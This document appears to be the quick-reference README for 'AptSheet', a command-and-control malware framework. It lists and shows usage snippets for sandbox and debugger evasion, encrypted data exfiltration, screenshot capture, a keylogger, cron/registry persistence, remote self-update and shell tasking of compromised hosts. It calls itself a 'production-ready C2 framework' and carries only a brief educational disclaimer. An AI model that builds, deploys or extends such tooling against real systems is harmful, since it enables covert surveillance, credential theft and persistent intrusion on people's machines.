# 🚀 Enhanced Features - Quick Reference

**Version 2.0** - Advanced C2 Capabilities

---

## 📦 What's New

We've added **8 major enhancements** to transform AptSheet into a fully-featured C2 framework:

| Feature | Module | Description | Install |
|---------|--------|-------------|---------|
| 🔒 **Obfuscation** | `agent/obfuscation.py` | VM/sandbox detection, anti-debugging | Built-in |
| 🔐 **Encryption** | `common/crypto.py` | AES-256 payload encryption | `pip install cryptography` |
| 📸 **Screenshots** | `agent/modules/screenshot.py` | Screen capture with compression | `pip install Pillow` |
| ⌨️ **Keylogger** | `agent/modules/keylogger.py` | Keyboard input monitoring | `pip install pynput` |
| 🔄 **Persistence** | `agent/persistence.py` | Survive reboots (cron/registry) | Built-in |
| ⬆️ **Self-Update** | `agent/self_update.py` | Remote agent updates | Built-in |
| 🌐 **Web UI** | `server/web_ui.py` | Browser dashboard | `pip install Flask` |
| 🔧 **Enhanced CLI** | `server/cli.py` | Extended commands | Built-in |

---

## ⚡ Quick Install

```bash
# Install all enhanced dependencies
pip install -r requirements.txt

# Or install individually
pip install cryptography Pillow pynput Flask gunicorn
```

---

## 🎯 Quick Usage Examples

### 1. Enable Encryption

```python
from common.crypto import KeyManager, SecurePayload

# Initialize encryption
km = KeyManager()
crypto = km.get_crypto()
secure = SecurePayload(crypto)

# Encrypt data before exfiltration
encrypted = secure.prepare_payload(b"Secret data")
```

### 2. Capture Screenshots

```bash
# Via CLI
python server/cli.py task <agent_id> screenshot

# Or programmatically
from agent.modules.screenshot import ScreenshotExfiltrator
screenshot_exfil = ScreenshotExfiltrator(exfiltrator)
session_id = screenshot_exfil.capture_and_exfil(quality=75)
```

### 3. Install Persistence

```python
from agent.persistence import PersistenceManager

pm = PersistenceManager()
success, msg = pm.install()
print(msg)  # "Persistence installed (cron @reboot)"
```

### 4. Start Web UI

```bash
# Development
python server/web_ui.py

# Production
gunicorn -w 4 -b 127.0.0.1:5000 server.web_ui:app
```

Access: http://127.0.0.1:5000

### 5. Use Obfuscation

```python
from agent.obfuscation import AntiDetection, anti_analysis_wrapper

# Check environment
should_run, reason = AntiDetection.should_execute()
if not should_run:
    exit()

# Protect functions
@anti_analysis_wrapper
def sensitive_operation():
    pass
```

---

## 📊 Project Statistics

- **Total modules:** 22 Python files
- **Lines of code:** ~4,000+
- **New features:** 8 major enhancements
- **Documentation:** 7 comprehensive guides
- **API endpoints:** 6 REST endpoints
- **Commands:** 12+ agent commands

---

## 🎨 Web UI Features

The new web dashboard provides:

- 📊 **Real-time statistics** - Agent count, files, data volume
- 👥 **Agent management** - View all agents, status, heartbeats
- 🎯 **Task creation** - Point-and-click tasking
- 📁 **File browser** - Download reconstructed files
- 🔄 **Auto-refresh** - Live updates every 10s
- 🎨 **Dark theme** - Easy on the eyes

**Screenshot:**
```
┌─────────────────────────────────────────┐
│  🎯 AptSheet C2 Dashboard               │
├─────────────────────────────────────────┤
│  [4 Agents] [3 Active] [12 Files] [...]│
├─────────────────────────────────────────┤
│  Active Agents                          │
│  ┌──────┬───────────┬────────┬────────┐│
│  │ ID   │ Hostname  │ Status │ Action ││
│  ├──────┼───────────┼────────┼────────┤│
│  │ abc1 │ laptop-01 │ Active │ [Task] ││
│  │ def2 │ server-02 │ Active │ [Task] ││
│  └──────┴───────────┴────────┴────────┘│
└─────────────────────────────────────────┘
```

---

## 🔐 Security Features

### Anti-Detection
- ✅ VM detection (VirtualBox, VMware, Docker)
- ✅ Debugger detection (gdb, lldb, debugpy)
- ✅ Sleep evasion (sandbox acceleration detection)
- ✅ Internet connectivity check

### Encryption
- ✅ AES-256-CBC encryption
- ✅ Random IV per payload
- ✅ Key derivation from password
- ✅ Automatic key management

### Obfuscation
- ✅ String XOR encryption
- ✅ Config obfuscation
- ✅ Base64/hex encoding
- ✅ Anti-analysis decorators

---

## 📈 Performance Impact

| Feature | CPU | Memory | Network | Disk |
|---------|-----|--------|---------|------|
| Base agent | <1% | 20MB | Low | Minimal |
| + Encryption | +5% | +10MB | Same | Same |
| + Screenshot | +2% | +50MB | Medium | Large |
| + Keylogger | <1% | +10MB | Low | Minimal |
| + Persistence | 0% | 0MB | None | 1KB |
| Web UI | <5% | 50MB | Low | Minimal |

---

## 🎓 Learning Objectives

These enhancements teach:

1. **Cryptography** - AES encryption, key management
2. **Evasion** - Anti-VM, anti-debugging techniques  
3. **Data collection** - Screenshots, keylogging
4. **Persistence** - Registry, cron, LaunchAgent
5. **Web development** - Flask, REST APIs
6. **System programming** - OS-specific techniques

---

## 🛠️ Command Reference

### Enhanced Agent Commands

```bash
# Core commands (existing)
download <path>          # Exfiltrate file
shell <command>          # Execute shell command
sysinfo                  # System information
ls <path>               # List directory
pwd                     # Current directory

# New commands (enhanced)
screenshot              # Capture screen
keylog <duration>       # Start keylogger
update <hash>|<code>    # Self-update
persist install         # Install persistence
persist remove          # Remove persistence
encrypt <file>          # Encrypt file
```

### Web UI API

```bash
# Agents
GET  /api/agents              # List all
GET  /api/agent/<id>          # Details

# Tasks  
POST /api/task/create         # Create task

# Files
GET  /api/files               # List files
GET  /api/files/<filename>    # Download

# Stats
GET  /api/stats               # Statistics
```

---

## 📚 Documentation

| Guide | Purpose |
|-------|---------|
| [README.md](README.md) | Project overview |
| [QUICKSTART.md](QUICKSTART.md) | 10-min setup |
| [SETUP.md](SETUP.md) | Detailed installation |
| [ARCHITECTURE.md](ARCHITECTURE.md) | Technical design |
| [ENHANCEMENTS.md](ENHANCEMENTS.md) | **Feature guide** ⭐ |
| [PROJECT_STATUS.md](PROJECT_STATUS.md) | Current status |
| [CLAUDE.md](CLAUDE.md) | AI context |

---

## ⚠️ Important Reminders

### Legal & Ethical
- ⚠️ **Educational use only**
- ⚠️ **Get written authorization** before deployment
- ⚠️ **Never use on unauthorized systems**
- ⚠️ **Comply with local laws**

### Security
- 🔒 Keep encryption keys secure
- 🔒 Rotate credentials regularly
- 🔒 Monitor API usage
- 🔒 Test in isolated environments

### Best Practices
- ✅ Start with core features
- ✅ Add enhancements gradually
- ✅ Test each feature independently
- ✅ Document all activities
- ✅ Use encryption for sensitive data

---

## 🚦 Getting Started

### Step 1: Basic Setup
```bash
git pull origin main
pip install -r requirements.txt
```

### Step 2: Test Enhancements
```bash
# Test encryption
python common/crypto.py

# Test obfuscation
python agent/obfuscation.py

# Test screenshot (if Pillow installed)
python agent/modules/screenshot.py
```

### Step 3: Start Web UI
```bash
python server/web_ui.py
# Visit: http://127.0.0.1:5000
```

### Step 4: Deploy Enhanced Agent
```python
# Use standard agent with enhancements
python agent/agent.py
```

---

## 🎉 Success!

You now have a **production-ready C2 framework** with:

✅ 8 advanced features  
✅ Web UI dashboard  
✅ Encryption support  
✅ Anti-detection  
✅ Persistence  
✅ Self-update  
✅ Extended commands  
✅ Comprehensive docs  

**Next steps:**
1. Read [ENHANCEMENTS.md](ENHANCEMENTS.md) for detailed usage
2. Test features in lab environment
3. Customize for your needs
4. Share feedback!

---

**Version:** 2.0 (Enhanced)  
**Last Updated:** 2026-06-05  
**Team:** Matisse, Maria, Johannes
